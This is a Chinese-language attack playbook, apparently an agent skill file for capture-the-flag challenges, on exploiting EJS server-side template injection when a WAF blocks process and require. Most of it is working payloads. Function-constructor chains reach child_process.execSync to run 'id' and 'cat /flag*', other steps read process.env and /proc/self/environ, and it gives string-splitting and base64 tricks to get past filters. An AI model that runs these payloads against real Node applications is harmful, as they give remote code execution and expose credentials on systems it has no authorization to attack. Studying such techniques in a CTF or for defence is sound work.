---
name: ejs-ssti
when: 是一个对话框/渲染服务，输入被拼进模板，怀疑 SSTI，但 process/require 被封
triggers: ssti, ejs, template, <%=, 对话框, node, 渲染, waf
---

# EJS 模板注入：绕开 process/require，从 `class` 和 `base` 走

## 适用
- 输入内容回显在页面里，且有模板语法痕迹（`<%= %>`、`{{ }}`、`${ }`）。
- 直接 `process`、`require`、`global` 被 WAF 拦（返回 400/403 或替换成 `***`）。

## 步骤
1. **确认注入点**：发 `<%= 7*7 %>`，回显 `49` 即 EJS（不是 49 就试 `{{7*7}}`、`${7*7}`）。
2. **确认可用上下文**：题目提示 WAF 特意留了 `class` 和 `base` 在渲染上下文里。
   意思是模板里能直接摸到 `class`（`Object.prototype.constructor` 一类）和 `base`（`Buffer`/`base64` 之类）。
   先探：
   ```
   <%= typeof base %>        -> 看是 function 还是 object
   <%= base.toString() %>
   <%= class.name %>
   ```
3. **用 `subclasses()` 找被带进上下文的构造函数**：
   ```
   <%= base.constructor.constructor('return 1')() %>        # 先看 Function 是否可达
   ```
   若 `Function` 可达：
   ```
   <%= base.constructor.constructor('return process')().version %>
   ```
   `process` 被拦就换成**它的别名**：
   ```
   <%= base.constructor.constructor('return globalThis')().process.mainModule.require('child_process').execSync('id') %>
   ```
4. **拿 `class` 侧的构造函数做无字符串 RCE**：EJS 上下文里 `Object`、`Function` 都可能在
   `subclasses()` 列表里，找到 `Function` 后 `new Function(...)` 不需要出现 `require` 字面量。
5. **执行命令读 flag**，优先读 `/flag`、`/flag.txt`、`process.env`、`/proc/self/environ`：
   ```
   <%= base.constructor.constructor('return process')().mainModule.require('child_process').execSync('cat /flag*').toString() %>
   ```
6. 命令被 WAF 拦就拆字符串：`'ca'+'t /fl'+'ag'`，或用 `Buffer.from('...','base64').toString()`。

## 判据
- 成功：响应里出现命令输出（`uid=0`、`flag{...}`）。
- 半成功：`Function` 可达但 `process` 为 undefined → 说明是 EJS 的沙箱环境，
  改用 `class.constructor` 或 `subclasses()` 里带 `require` 的构造函数。
- 失败：`<%= 7*7 %>` 原样回显 → 不是 EJS，改试其他模板/或换参数。

## 失败分支
- 完全回显：模板只渲染一次且输入在数据位（`<%= data %>` 已转义）→ 找**第二处**输入（搜索框、文件名、HTML 邮件模板）。
- 只允许数字：用 `1..constructor` 这类链式取属性跳过字符过滤。
- 有长度上限：分多次注入，把 payload 写进 cookie 或文件名，再在模板里引用。
